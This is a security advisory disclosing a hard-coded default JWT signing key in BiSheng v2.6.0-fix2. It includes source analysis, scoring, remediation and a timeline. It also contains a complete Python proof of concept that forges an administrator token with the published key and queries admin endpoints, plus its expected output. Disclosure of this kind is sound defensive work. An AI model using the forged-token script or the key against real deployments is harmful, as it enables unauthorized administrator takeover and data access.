# BiSheng v2.6.0-fix2 hard-coded default JWT signing key allows administrator impersonation (CWE-321, CVSS 9.8)

## Summary

BiSheng v2.6.0-fix2 ships a fixed, public default JWT signing key (`jwt_secret`) in its settings model, and the shipped configuration never overrides it. An unauthenticated attacker who can reach the backend can sign an HS256 token offline with that default key and a forged `sub` claim for user 1, present it as the `access_token_cookie` cookie, and be accepted as the initial administrator. No account, password, session, or user interaction is required, and the only extra claim checked is the user's `token_version`, a small enumerable integer. Dynamically verified on 2026-11-19 against a default deployment: the default-key token returned HTTP 200 with the real `user_id=1` administrator record, while a wrong key, a near-miss key, `alg=none`, a wrong issuer, an expired `exp`, and `Authorization: Bearer` were all rejected.

## Details

The chain has five links: a default secret in the settings model, a configuration loader that keeps class defaults for absent keys, a JWT implementation that signs and verifies with that secret, an identity loader that trusts the decoded `sub` claim, and a single small-integer check that does not act as a secret.

**Link 1 — the default secret is a public literal.** The settings model carries a fixed string as the field default:

```python
# src/backend/bisheng/core/config/settings.py:751
jwt_secret: str = "secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ"
```

The settings model is a plain pydantic `BaseModel` (not `BaseSettings`), so the field is populated only from the keys present in the YAML (plus explicit `!env` YAML values); the shipped configuration has no jwt key. Nothing warns or refuses to start when the default is in use.

**Link 2 — the shipped configuration keeps the default.** `load_settings_from_yaml` reads the deployment `config.yaml` and instantiates the settings object with only the keys present in the file:

```python
# src/backend/bisheng/common/services/config_service.py:91,110
def load_settings_from_yaml(cls, file_path: str) -> "ConfigService":
    ...
    return ConfigService(**settings_dict)
```

Any absent key keeps the pydantic class default. We checked every override vector on the tested deployment: `docker/bisheng/config/config.yaml` (12 top-level keys: database_url, database_pool, redis_url, openfga, sso_sync, celery_redis_url, knowledge_file_worker, celery_task, vector_stores, object_storage, environment, logger_conf — no jwt key), the compose files, the `.env` files, `initdb_config.yaml`, the MySQL config table (0 rows with a jwt key), and the process environment of the running backend. None sets `jwt_secret`, so the running backend signs and verifies with the public literal. No shipped config template, compose file, or deployment document instructs operators to set `jwt_secret`; the only reference is the hard-coded default in `settings.py:751`.

**Link 3 — AuthJwt signs and verifies HS256 with that value.** The JWT service takes the setting directly and reads the token from the `access_token_cookie` cookie, exactly as a legitimate login would set it:

```python
# src/backend/bisheng/user/domain/services/auth.py:127-143
self.jwt_secret = settings.jwt_secret
self.cookie_conf = settings.cookie_conf
self._access_cookie_key = "access_token_cookie"
self._encode_algorithm = "HS256"
self._decode_algorithms = [self._encode_algorithm]

def create_access_token(self, subject: dict) -> str:
    """create jwt token"""
    if isinstance(subject, dict):
        subject = json.dumps(subject)
    payload = {
        "sub": subject,
        "exp": int(datetime.now(UTC).timestamp()) + self.cookie_conf.jwt_token_expire_time,
        "iss": self.cookie_conf.jwt_iss,
    }
    token = jwt.encode(payload, self.jwt_secret, algorithm=self._encode_algorithm)
    return token
```

```python
# src/backend/bisheng/user/domain/services/auth.py:162-168
def get_subject(
    self, auth_from: str = "request", token: str | None = None, websocket: WebSocket | None = None
) -> dict:
    """decode jwt token"""
    if auth_from == "request":
        if not token:
            token = self.req.cookies.get(self._access_cookie_key)
```

**Link 4 — verification trusts the `sub` claim and loads real roles.** The decoded subject is not bound to any server-issued session or nonce; `get_login_user` uses the claimed `user_id` to load the real roles from the database:

```python
# src/backend/bisheng/user/domain/services/auth.py:591-598
async def get_login_user(cls, auth_jwt: AuthJwt = Depends()) -> Self:
    subject = auth_jwt.get_subject()
    return await cls.init_login_user(
        user_id=subject["user_id"],
        user_name=subject["user_name"],
        tenant_id=subject.get("tenant_id", DEFAULT_TENANT_ID),
        token_version=int(subject.get("token_version", 0) or 0),
    )
```

User 1 is the initial administrator. `AdminRole = 1` (`src/backend/bisheng/database/constants.py:6`), and `is_admin()` returns true when any role id equals 1 (`auth.py:229-237`). `init_data.py:102-123` creates `user_id=1` with the admin role when `settings.admin` is configured; without that, the first registrant is forced to `user_id=1` and receives `UserRole(user_id=1, role_id=AdminRole)` (`user/domain/services/user.py:274-283`, `user/domain/models/user.py:371-383`).

**Link 5 — `token_version` is the only additional token-claim check, and it is not a secret.** The HTTP middleware compares the token's `token_version` claim with the database value:

```python
# src/backend/bisheng/utils/http_middleware.py:246-256
user_id = subject.get("user_id")
payload_tv = int(subject.get("token_version", 0) or 0)
if user_id and not await _validate_token_version(user_id, payload_tv):
    return JSONResponse(
        status_code=401,
        content={
            "status_code": 19103,
            "status_message": "token_version mismatch — please re-login",
            "data": None,
        },
    )
```

```python
# src/backend/bisheng/utils/http_middleware.py:124-142
async def _validate_token_version(
    user_id: int,
    payload_token_version: int,
) -> bool:
    ...
    current = await UserDao.aget_token_version(user_id)
    ...
    return int(current) == int(payload_token_version)
```

It is a small, incrementing integer (0 on a fresh user, `1` here) and is enumerable. A correct guess is accepted, and a wrong value is rejected with business status 19103; wrong values can be retried without lockout (8 consecutive `token_version=0` attempts all returned 19103), and the check fails open on any database or Redis lookup exception (`http_middleware.py:130-141`). It does not make the token unguessable.

**Why this is a vulnerability.** We tested and rejected the alternative explanations:

- "The default is a placeholder that deployments override." It is not enforced. The shipped config.yaml, compose files, `.env`, `initdb_config.yaml`, and the MySQL config table contain no jwt key, and the runtime value equals the literal.
- "The key is random or unguessable." It is a fixed constant in the public source tree; anyone who can read the repository knows it.
- "Signature verification still requires a token the server issued." Verification only checks HS256 with this key and issuer `bisheng`, then trusts `sub`. There is no session store, nonce, or server-issued binding.
- "`token_version` blocks forgery." It is a small integer compared with the database value; it is enumerable and not secret.
- "A forged identity still fails authorization." `get_login_user` loads the real roles for the claimed `user_id`; user 1 maps to `AdminRole = 1`, and `/api/v1/user/info` returned `role=admin`, `can_manage_user_groups=true`, and the full admin menu (admin/model/tool/mcp).
- "Only an `Authorization` header works." The token is accepted from the `access_token_cookie` cookie, the same channel a normal login uses; `Authorization: Bearer` was rejected in testing.

This advisory presents the reporter's own source analysis and dynamic verification and makes no claim about any third-party identifier.

**Version support.** The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this 9.8 Critical report is filed under. This report is verified on v2.6.0-fix2, published as a GitHub Release on 2026-08-11 (commit `09b9b4d8`). The later tag v2.6.0-fix3 (2026-09-30, commit `6316b360`) is not a GitHub Release and was not tested for this issue; its `settings.py:736` still contains the hard-coded default. The latest release, v3.0.2 (2026-11-17), was not tested and is not claimed affected.

**Patched versions.** None on the 2.6.x line. The fix first shipped in v3.0.0 (2026-11-04; source-verified, not dynamically tested) and is inherited by v3.0.1 and v3.0.2. In v3.0.0 the settings model no longer carries a literal default (`jwt_secret: str = ""`), and `AuthJwt` resolves the key through `resolve_jwt_secret()` in `src/backend/bisheng/user/domain/services/jwt_secret.py`; that module's `LEGACY_JWT_SECRETS` includes `secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ` and otherwise generates and persists a random secret. The 2.6.x branch was not backported. Upgrade to 3.0.0+ as the patched path.

## Proof of Concept

Dynamically verified against BiSheng v2.6.0-fix2 on 2026-11-19 (default deployment on `127.0.0.1:7860`, no credentials used at any step). The script issues read-only `GET` requests only and modifies no server state.

**Preconditions:**

- A network-reachable BiSheng deployment; the shipped compose publishes the backend on `7860` (`docker/docker-compose.yml:85-86`).
- The instance is initialized and user 1 (the initial administrator) exists with `role_id` 1 (`AdminRole`).
- The deployment did not override `jwt_secret` in `config.yaml`, the compose files, `.env`, or the database config table.
- The `token_version` claim must equal user 1's database value. In the tested deployment that value is `1`; it is a small integer and is enumerable. Set `BISHENG_TOKEN_VERSION` if your value differs.
- Tested on v2.6.0-fix2 (commit `09b9b4d8`). The shipped compose default image tag may be older, so pin the backend image to `dataelement/bisheng-backend:v2.6.0-fix2` before reproducing.

**Steps:**

1. Forge an HS256 token with the public default key and `sub={"user_id":1,"user_name":"bisheng-admin","tenant_id":1,"token_version":1}`.
2. Send it as the `access_token_cookie` cookie to `GET /api/v1/user/admin`.
3. Observe HTTP 200 with the real `user_id=1` administrator record.
4. Send the same token to `GET /api/v1/user/info` and observe the administrator profile.
5. Negative controls: no token, a wrong key, and a wrong `token_version` are all rejected.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PoC — BiSheng v2.6.0-fix2 hard-coded default JWT signing key
============================================================
CWE-321: Use of Hard-coded Cryptographic Key

Affected product: BiSheng v2.6.0-fix2 (dataelement/bisheng)
Affected components:
    - src/backend/bisheng/core/config/settings.py:751
        jwt_secret: str = "secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ"
    - src/backend/bisheng/user/domain/services/auth.py:127-143,179-187
        AuthJwt signs and verifies HS256 with settings.jwt_secret; the token is
        read from the access_token_cookie cookie (auth.py:162-168)
    - src/backend/bisheng/user/domain/services/auth.py:591-598
        get_login_user trusts the sub claim and loads the real roles for user_id
    - src/backend/bisheng/database/constants.py:6
        AdminRole = 1

Summary:
  The default jwt_secret is a public literal and the shipped configuration does
  not override it. An unauthenticated attacker signs an HS256 token offline with
  that key and sub={"user_id":1,...}, presents it as the access_token_cookie
  cookie, and is accepted as the initial administrator. The only additional
  claim checked is token_version, a small enumerable integer.

Verification logic (read-only GET requests only):
  [Case A] no token                          -> must be 401
  [Case B] token signed with a wrong key     -> must be 401
  [Case C] default-key token for user 1      -> must be 200 with the real root record
  [Case D] default-key token, wrong token_version -> must be 401 (19103)
  [Case E] forged identity reads /api/v1/user/info -> must be 200 with admin flags

Test environment:
  - BiSheng v2.6.0-fix2 (http://127.0.0.1:7860)
  - Python 3.11+ (standard library only; no third-party dependencies)
  - Windows 11 / Linux (cross-platform)

Usage:
  export BISHENG_BASE=http://127.0.0.1:7860
  export BISHENG_TOKEN_VERSION=1
  python3 <this-file>.py
"""

import base64
import hashlib
import hmac
import json
import os
import secrets
import sys
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
DEFAULT_SECRET = "secret_cF2kD4lW9wY4zL7eX1zX9vS1fA7eW4lQ"
WRONG_SECRET = "definitely-not-the-bisheng-signing-key-20261119"
ISSUER = "bisheng"
TOKEN_VERSION = int(os.environ.get("BISHENG_TOKEN_VERSION", "1"))
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)


def b64url(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def forge(secret, subject):
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "sub": json.dumps(subject, separators=(",", ":")),
        "exp": int(time.time()) + 3600,
        "iss": ISSUER,
        "jti": MARKER,
    }
    signing_input = ".".join([
        b64url(json.dumps(header, separators=(",", ":")).encode("utf-8")),
        b64url(json.dumps(payload, separators=(",", ":")).encode("utf-8")),
    ])
    signature = hmac.new(
        secret.encode("utf-8"), signing_input.encode("ascii"), hashlib.sha256
    ).digest()
    return signing_input + "." + b64url(signature)


def get(path, token=None):
    request = urllib.request.Request(BASE + path, method="GET")
    if token is not None:
        request.add_header("Cookie", "access_token_cookie=" + token)
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def find_user(body, user_id):
    try:
        document = json.loads(body)
    except Exception:
        return None
    stack = [document]
    while stack:
        item = stack.pop()
        if isinstance(item, dict):
            if item.get("user_id") == user_id:
                return item
            stack.extend(item.values())
        elif isinstance(item, list):
            stack.extend(item)
    return None


def show(label, status, body, limit=300):
    print("[*] %s: HTTP %s" % (label, status))
    print("    " + body[:limit].replace("\n", " "))


root_subject = {
    "user_id": 1,
    "user_name": "bisheng-admin",
    "tenant_id": 1,
    "token_version": TOKEN_VERSION,
}
wrong_tv_subject = dict(root_subject)
wrong_tv_subject["token_version"] = 0 if TOKEN_VERSION != 0 else 2

root_token = forge(DEFAULT_SECRET, root_subject)
wrong_key_token = forge(WRONG_SECRET, root_subject)
wrong_tv_token = forge(DEFAULT_SECRET, wrong_tv_subject)

# Case A: a request with no token must be rejected.
status_a, body_a = get("/api/v1/user/admin")
show("A no token", status_a, body_a)

# Case B: a token signed with a different key must be rejected.
status_b, body_b = get("/api/v1/user/admin", wrong_key_token)
show("B wrong key", status_b, body_b)

# Case C: a token signed with the shipped default key, claiming user 1.
status_c, body_c = get("/api/v1/user/admin", root_token)
show("C default-key root token", status_c, body_c)
admin_record = find_user(body_c, 1)
print("    root record found:", admin_record is not None)
if admin_record is not None:
    print("    user_id:", admin_record.get("user_id"))
    print("    user_name:", admin_record.get("user_name"))
    print("    create_time:", admin_record.get("create_time"))

# Case D: a correct-key token with the wrong token_version must be rejected.
status_d, body_d = get("/api/v1/user/admin", wrong_tv_token)
show("D wrong token_version", status_d, body_d)

# Case E: the forged identity reads its own profile and admin flags.
status_e, body_e = get("/api/v1/user/info", root_token)
show("E forged identity profile", status_e, body_e, limit=2000)
try:
    profile = json.loads(body_e).get("data") or {}
except Exception:
    profile = {}
print("    role:", profile.get("role"))
print("    can_manage_user_groups:", profile.get("can_manage_user_groups"))

ok = (
    status_a == 401
    and status_b == 401
    and status_c == 200
    and admin_record is not None
    and status_d == 401
    and status_e == 200
    and profile.get("role") == "admin"
)
print("[*] marker:", MARKER)
print("OVERALL:", "PASS" if ok else "FAIL")
sys.exit(0 if ok else 1)
```

**Expected result** (2026-11-19 verification run):

```
[*] A no token: HTTP 401
    {"detail":""}
[*] B wrong key: HTTP 401
    {"detail":""}
[*] C default-key root token: HTTP 200
    {"status_code":200,...,"data":[{"user_id":1,"user_name":"bisheng-admin","create_time":"2026-11-11T21:25:31",...}]}
    root record found: True
    user_id: 1
    user_name: bisheng-admin
    create_time: 2026-11-11T21:25:31
[*] D wrong token_version: HTTP 401
    {"status_code":19103,"status_message":"token_version mismatch — please re-login","data":null}
[*] E forged identity profile: HTTP 200
    {"status_code":200,...,"role":"admin",...,"can_manage_user_groups":true,...}
    role: admin
    can_manage_user_groups: True
[*] marker: BISHENG_MARKER_<random>
OVERALL: PASS
```

**Adversarial controls.** An independent reviewer reran the checks with a near-miss key (one extra trailing character appended), `alg=none`, a wrong issuer, an expired `exp`, and `Authorization: Bearer`; all returned 401. Only the correct key delivered through `access_token_cookie` returned 200 with the real root record. `token_version` values 0, 2, and 3 returned 19103, while 1 returned 200.

**Cleanup.** None required. Every request is a read-only GET and no server state is created or changed. Discard the forged tokens after the run.

## Impact

- **Type:** use of a hard-coded cryptographic key (CWE-321) as the JWT signing secret, leading to authentication bypass and privilege escalation; hard-coded credentials (CWE-798) as the secondary classification.
- **Who is impacted:** deployments that use the shipped default `jwt_secret`, which is the default outcome because `config.yaml`, the compose files, `.env`, `initdb_config.yaml`, and the database config table contain no jwt key. Any deployment reachable over the network is affected; no guest-access setting or operator action is needed.
- **Preconditions:** network reachability to the backend (the shipped compose publishes `7860:7860`); user 1 exists; the default key was not overridden. No credentials or user interaction.
- **Attacker capabilities:** forge an HS256 token for any `user_id`, including user 1, without any account; act with the full administrator role (users, tenants, roles, models, MCP/tool configuration, approval settings); read tenant data visible to the impersonated user; change or delete administrative objects; repeat the attack while the key and `token_version` stay unchanged.
- **CVSS:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 9.8 (Critical).
  - AV:N — the backend is reachable over the network (compose publishes `7860:7860`).
  - AC:L — the default key is public and the token is forged offline; the only guess is a small `token_version` integer, and the 19103-vs-200 differential makes it trivially enumerable.
  - PR:N — no credentials are required.
  - UI:N — no other user interaction is required.
  - S:U — the forged identity operates inside the same deployment's authorization scope.
  - C:H / I:H / A:H — full read of tenant data and administrative configuration; full administrative write through the user, role, tenant, model, and configuration menus; the administrator can disable accounts or break the service.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None on the 2.6.x line. The fix first shipped in v3.0.0 (2026-11-04; source-verified, not dynamically tested) and is inherited by v3.0.1 and v3.0.2. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The 2.6.x branch was not backported with this fix as of the date of this advisory.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Critical` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| **Score** | `9.8` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1 − (1 − 0.56)^3 = 0.914816; Impact (S:U) = 6.42 × 0.914816 = 5.873119; Exploitability = 8.22 × 0.85 × 0.77 × 0.85 × 0.85 = 3.887043; Base = roundup(5.873119 + 3.887043) = 9.8.

Alternative scoring: if the JWT signing boundary is treated as a separate security scope, S:C gives 10.0 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`); if availability impact is partial, A:L gives 9.4; if no availability impact is accepted, A:N gives 9.1.

## Remediation

**Temporary mitigations:**

1. Override `jwt_secret` in `config.yaml` or an environment variable with a high-entropy random value, and rotate the key on existing deployments.
2. Restrict administrative endpoints at the gateway and expose the backend only to trusted networks.
3. Monitor for anomalous `access_token_cookie` use and `token_version` probing.

**Code-level fix direction:**

1. Remove the shipped default; require `jwt_secret` from an environment variable or secret manager and refuse to start if it is missing or equal to any published default.
2. Add a startup check that logs or aborts when the default value is in use.
3. Bind tokens to server-side state (a per-user session or nonce, or a keyed `jti` allowlist) so a token cannot be minted from the key alone.
4. Upgrade to 3.0.0+ (`settings.py` `jwt_secret: str = ""` plus `resolve_jwt_secret()` in `jwt_secret.py`, whose `LEGACY_JWT_SECRETS` includes this public default).

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-321 | Use of Hard-coded Cryptographic Key | The JWT signing key is a fixed literal in the public settings model (`settings.py:751`) and the shipped configuration does not override it |
| 2 | CWE-798 | Use of Hard-coded Credentials | The same literal acts as a credential: anyone who reads the source can sign a valid token |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-01 | Discovered during an authorization review (static analysis) |
| 2026-11-19 | Dynamically verified against v2.6.0-fix2 (4/4 control cases; adversarial controls) |
| 2026-11-23 | Reported privately to the vendor (GitHub Security Advisory GHSA-vh29-6742-5c76) |
| 2026-12-08 | This advisory published (vendor's 10-business-day response window expired 2026-12-07 with no response) |
| 2026-12-10 | Reported to the vendor (public GitHub issue [#2938](https://github.com/dataelement/bisheng/issues/2938)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
